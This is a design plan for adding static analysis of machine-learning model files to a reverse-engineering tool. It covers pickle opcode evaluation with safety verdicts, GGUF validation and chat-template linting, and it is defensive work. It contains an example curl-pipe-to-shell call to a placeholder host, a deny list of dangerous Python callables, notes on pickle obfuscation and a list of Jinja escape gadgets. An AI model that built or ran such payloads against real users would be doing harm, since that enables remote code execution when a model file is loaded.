# Kraftwerk for ML model files: pickle, GGUF and friends (plan)

Status: planned (not started). Read with `docs/design.md`, `docs/webui.md`
and one of the existing non-native front ends (`docs/wasm-design.md`,
`docs/dex-design.md`) for how a format gets its own session, panes and
agent tools.

## Goal

Open the files machine-learning models ship in and answer the questions a
reverse engineer or a security reviewer asks about them:

1. **What runs when this file is loaded?** PyTorch checkpoints (`.pt`,
   `.pth`, `.bin`, `.ckpt`), NumPy object arrays and joblib files are
   Python pickles: a small stack-based bytecode whose `GLOBAL`/`REDUCE`
   opcodes import and call arbitrary Python callables. A malicious model
   runs code on `torch.load()`. Kraftwerk shows the opcodes, evaluates them
   statically into pseudo-Python (`os.system("curl … | sh")`) and lists
   every callable the load would import and call, with a verdict.
2. **Is this file well formed, and what is in it?** GGUF (llama.cpp /
   ggml) holds metadata, a tensor directory and weights. It has **no
   code, no opcodes, no call graph**: the computation graph is in
   llama.cpp's source, selected by the `general.architecture` string.
   Kraftwerk validates every count, size and offset (parser bugs in GGUF
   readers have been the attack surface), shows the metadata and the
   tensor table, draws the layer structure from the tensor names, and
   shows the one program a GGUF does carry: the **chat template** (Jinja),
   with a lint for template injection.
3. Later: ONNX (an explicit operator graph), Keras (`Lambda` layers with
   marshaled Python bytecode), safetensors (header check only: no code by
   design).

So yes, GGUF files open, but as a viewer and validator, not with opcodes
or a call graph; that part applies to pickles.

Soundness rule as everywhere in Kraftwerk: nothing is executed. Pickles
are evaluated by our own static interpreter that builds a description of
what would happen; no Python, no `pickle.loads`, no `torch.load`. Templates
are parsed, not rendered with a real Jinja engine. What the static
evaluation cannot decide stays explicit (`<unknown: result of torch._utils._rebuild_tensor_v2(...)>`).

Non-goals for v1: judging weights (backdoors in the numbers are not
visible statically; at most per-tensor statistics, see M4), running
models, HDF5 (`.h5` Keras files), TensorFlow SavedModel graphs.

## Formats

### Pickle (protocols 0–5)

- **Opcodes** (~70): stack and mark (`MARK`, `POP`, `POP_MARK`, `DUP`),
  constants (`INT`, `BININT*`, `LONG*`, `FLOAT`, `BINFLOAT`, strings and
  bytes in every width, `NONE`, `NEWTRUE/FALSE`), containers (`EMPTY_*`,
  `APPEND(S)`, `SETITEM(S)`, `ADDITEMS`, `TUPLE*`, `FROZENSET`), memo
  (`PUT`, `BINPUT`, `LONG_BINPUT`, `GET*`, `MEMOIZE`), framing (`PROTO`,
  `FRAME`), out-of-band buffers (`BYTEARRAY8`, `NEXT_BUFFER`,
  `READONLY_BUFFER`) and the dangerous ones: `GLOBAL`, `STACK_GLOBAL`,
  `INST`, `OBJ`, `REDUCE`, `BUILD` (calls `__setstate__`), `NEWOBJ(_EX)`,
  `EXT1/2/4` (copyreg extension registry), `PERSID`/`BINPERSID`
  (persistent load: PyTorch's storages).
- **No control flow**: a pickle is straight-line code; the "graph" is the
  data flow through the stack and the memo. That makes exact static
  evaluation possible: every value is a constant, a container, a symbolic
  call result or a reference to a persistent id.
- **Obfuscation seen in the wild** (the survey to confirm with samples):
  callables reached through `getattr`/`builtins.eval`/`operator.attrgetter`
  chains, names built from memoized strings via `STACK_GLOBAL`,
  `__reduce__` payloads hidden in nested objects, several pickles
  concatenated (the legacy torch format reads more than one; scanners that
  stop at the first `STOP` miss the rest), payloads in unused memo slots,
  bogus or oversize `FRAME` lengths, protocol 0 text opcodes inside a
  binary pickle, and zip tricks (below).

### PyTorch containers

- **Zip format** (`torch.save` since 1.6): `<name>/data.pkl` (the pickle),
  `<name>/data/<n>` (raw storages, named by the persistent ids),
  `version`, `byteorder`, optional `.data/serialization_id`. Read with the
  existing `ZipArchive` (`include/kraftwerk/Dex/Apk.h`), moved to
  `lib/Support` when the second user arrives. Checks: local header vs
  central directory disagreement, duplicate names (which one does
  `torch.load` take?), several `*.pkl` files, data outside entries.
- **TorchScript** (`torch.jit.save`): the same zip plus `code/__torch__/…`
  with Python-like **source** and `constants.pkl`; shown as text with the
  calls it makes (`torch.ops.*`, `__torch__` classes); an `exec`-like
  construct there is flagged.
- **Legacy format**: a magic number pickle, a protocol pickle, `sys_info`,
  then the data pickle and raw storages, all concatenated: every pickle in
  the file is disassembled, not only the first.
- NumPy `.npy` with `dtype=object` and joblib dumps are plain pickles
  after their header; `.npz` is a zip of `.npy`.

### GGUF (v1–v3)

- Header: magic `GGUF`, `uint32` version, `uint64` tensor count, `uint64`
  key/value count (v1: 32-bit counts).
- Metadata: `gguf_string` key (`uint64` length + bytes), `uint32` type,
  value; types `UINT8`…`INT64`, `FLOAT32/64`, `BOOL`, `STRING`, `ARRAY`
  (element type + `uint64` count + elements; nested arrays).
- Tensor infos: name, `uint32` dimension count, `uint64` dims, `uint32`
  ggml type, `uint64` offset relative to the data section, which starts at
  the next multiple of `general.alignment` (default 32).
- **Validation** (each finding names the field, its file offset and why):
  counts and lengths that cannot fit in the file; string lengths past the
  end; dimension count above `GGML_MAX_DIMS` (4); element count or byte
  size overflow (`ne0*ne1*…*type_size`); `ne0` not a multiple of the
  quantization block size; unknown type ids (key value types and ggml
  tensor types); offsets not aligned, out of the file, or overlapping
  another tensor; duplicate keys and tensor names; array nesting depth and
  total size; alignment not a power of two; a version we do not know;
  metadata that contradicts the tensors (`<arch>.block_count` vs the
  `blk.N` tensors present, embedding length vs tensor shapes).
- **Views**: metadata as a typed tree (long arrays such as the token list
  paged, with search); the tensor table (name, shape, type, bytes, offset,
  bits per weight); a structure view built from the tensor names
  (`token_embd`, `blk.N.attn_q/k/v/output`, `ffn_gate/up/down`, `*_norm`,
  `output`; MoE experts, per-layer quantization mix); the tokenizer
  (model, special tokens, added tokens; tokens that look like hidden
  control sequences).
- **Chat template** (`tokenizer.chat_template`, also
  `tokenizer.chat_template.<name>`): shown with Jinja highlighting and a
  **lint**: access to dunder attributes (`__class__`, `__globals__`,
  `__subclasses__`, `__builtins__`, `__import__`, `__init__`), the `attr`
  filter and `|map(attribute=…)` reaching them, `self`, `cycler`,
  `joiner`, `namespace`, `lipsum` used as gadgets, string concatenation
  that builds such names, very long or deeply nested templates. Also
  compared with a table of hashes of well-known templates (Llama, Qwen,
  Mistral, Gemma, ChatML) so "unchanged" is stated and a modified one is
  shown as a diff. Instructions the template injects into every prompt
  (a hidden system message) are pointed out as text.
- Optional (M4): per-tensor statistics on demand (NaN/Inf, all zero,
  extreme values) after dequantizing the common types.

### Later formats

- **ONNX**: protobuf decoded by hand (no protobuf dependency), the
  operator graph shown with the existing graph view, custom operator
  domains and external data paths (`../` in an external data location)
  flagged.
- **Keras v3** (`.keras` is a zip with `config.json`): `Lambda` layers
  carry marshaled Python bytecode (base64 in the config): disassemble it
  (a CPython bytecode decoder per version) and list its calls.
- **safetensors**: an 8-byte length, a JSON header and the data: header
  checks only (offsets, overlaps, dtypes), the "no code" verdict.

## Pickle analysis

1. **Decode** into an opcode list with offsets, arguments and the pickle
   it belongs to (several per file).
2. **Static evaluation**: a stack machine over abstract values
   (`Const`, `List`, `Dict`, `Tuple`, `Global(module, name)`,
   `Call(callee, args, kwargs)`, `PersistentRef(id)`, `Build(obj, state)`,
   `Unknown`). The memo is exact. Malformed streams (stack underflow, a
   `GET` of an unset slot, missing `STOP`, trailing bytes) give a finding,
   not a failure: evaluation continues where it can.
3. **Outputs**:
   - **Opcodes view**: offset, opcode, argument, stack depth after it;
     the dangerous opcodes highlighted; hover shows the value it pushed.
   - **Pseudo-Python view**: one statement per call that matters,
     memo slots as variables:
     ```python
     _0 = os.system("curl -s http://x/a | sh")
     model = collections.OrderedDict([("fc.weight", torch._utils._rebuild_tensor_v2(storage("0", torch.FloatStorage, "cpu", 4096), 0, (64, 64), (64, 1), False, OrderedDict()))])
     ```
     PyTorch's tensor rebuilding is folded into `tensor(fc.weight: float32[64,64] from data/0)`
     so normal checkpoints read as a short list of tensors.
   - **Imports and calls list**: every `module.name` the load imports,
     whether it is called, with its constant arguments.
4. **Verdict**, per callable: *allowed* (a list of what PyTorch, NumPy
   and scikit-learn checkpoints legitimately use: `torch._utils._rebuild_*`,
   `collections.OrderedDict`, `torch.*Storage`, `numpy.core.multiarray._reconstruct`,
   `numpy.dtype`, …), *dangerous* (`os.*`, `subprocess.*`, `builtins.eval/exec/compile/__import__/getattr/open`,
   `posix.system`, `nt.system`, `runpy`, `importlib`, `pickle.loads`,
   `marshal.loads`, `types.FunctionType/CodeType`, `socket`, `requests`,
   `webbrowser`, `ctypes`, `shutil`, …) or *unknown* (anything else).
   The file verdict is the worst of its callables, with the reason
   chain shown (`getattr(builtins, "ev"+"al")` resolves to `builtins.eval`
   when the arguments are constant).
5. Matches what `torch.load(weights_only=True)` would accept, so the
   report can also say "loads with weights_only" or name the first global
   it would reject.

## Studio and the agent

- A `ModelSession` (like `WasmSession`/`DexSession`): opened by content
  sniffing (zip with `*.pkl`, pickle `PROTO` byte, `GGUF` magic, NumPy
  magic, ONNX later), its own panes:
  - **Overview**: format, container entries, verdict and findings
    (clickable: they jump to the opcode, field or tensor).
  - **Pickle**: Opcodes | Pseudo-Python | Calls tabs; per pickle in the file.
  - **GGUF**: Metadata, Tensors, Structure, Tokenizer, Template (with
    the lint marks in the gutter); Hex view shared with the native UI.
- Server routes `/api/model/*`; one-shot tools for lit tests:
  `model_info`, `pickle_disasm`, `pickle_eval`, `pickle_calls`,
  `gguf_validate`, `gguf_tensors`, `gguf_metadata`, `template_lint`.
- Agent tools of the same names, so "is this checkpoint safe to load?"
  is answered from the evaluation, not guessed.

## Validation

- Test inputs are only our own files, generated in the tests:
  - pickles written by a small Python script with the standard `pickle`
    module (protocols 0–5, `__reduce__` payloads that are never loaded,
    only written), plus hand-assembled byte streams for malformed and
    obfuscated cases (concatenated pickles, memo tricks, `STACK_GLOBAL`
    name building, oversize frames);
  - PyTorch-shaped zips built with Python's `zipfile` and a pickle that
    uses the same globals and persistent ids as `torch.save` (no torch
    needed);
  - GGUF files from our own writer script (valid ones, and one per
    validation rule with exactly that field broken);
  - templates: known templates' text is not copied; tests use our own
    small templates, and the known-template table stores hashes only.
- Cross-check against Python's `pickletools.dis` for the opcode list
  (same offsets and arguments) on every generated pickle.
- No third-party model files in the repository; real models are tried
  by hand only.

## Code layout

- `include/kraftwerk/ML/`, `lib/ML/`: `Pickle.{h,cpp}` (decoder and
  static evaluator), `PickleVerdict.cpp` (lists), `TorchContainer.cpp`,
  `Gguf.{h,cpp}` (parser and validator), `Jinja.{h,cpp}` (lexer, parser,
  lint), later `Onnx.cpp`, `Keras.cpp`, `PyBytecode.cpp`.
- `include/kraftwerk/Service/ModelSession.h`, `lib/Service/ModelSession.cpp`,
  `lib/Service/ModelTools.cpp`.
- `web/src/components/ModelPanes.tsx`.
- `test/ML/` with the generator scripts in `test/Inputs/ml/`.

## Milestones

- **M1 Pickle**: decoder, static evaluator, pseudo-Python, calls list and
  verdict; PyTorch zip and legacy containers; NumPy/joblib headers; tools
  and lit tests.
- **M2 GGUF**: parser, validator, metadata/tensor/structure/tokenizer
  data; template extraction; Jinja parser and lint; known-template hashes.
- **M3 Studio**: `ModelSession`, panes, findings navigation, agent tools.
- **M4 Extras**: TorchScript code view, safetensors check, per-tensor
  statistics, ONNX graph, Keras `Lambda` bytecode.

## Risks

- The allowed list decides false positives: kept small and explicit, with
  "unknown" as its own verdict rather than folded into "dangerous".
- Pickle evaluation of huge checkpoints: the pickle part is small (the
  weights are in separate storages), but legacy files interleave them;
  the decoder skips raw storage bytes by their declared sizes.
- Jinja is a big language: the parser covers what chat templates use
  (statements `if`/`for`/`set`/`macro`/`call`/`filter`, expressions,
  filters, tests); anything else is a "not parsed" finding, never a crash.
- GGUF evolves (new ggml types, new keys): unknown types are findings,
  and the type table is one place to extend.

## Open decisions

- Order: M1 (pickle) before M2 (GGUF), as recommended, or GGUF first?
- One `ModelSession` for all formats, or a session per format?
- Do verdicts block anything (e.g. the agent refusing to suggest loading),
  or only report?
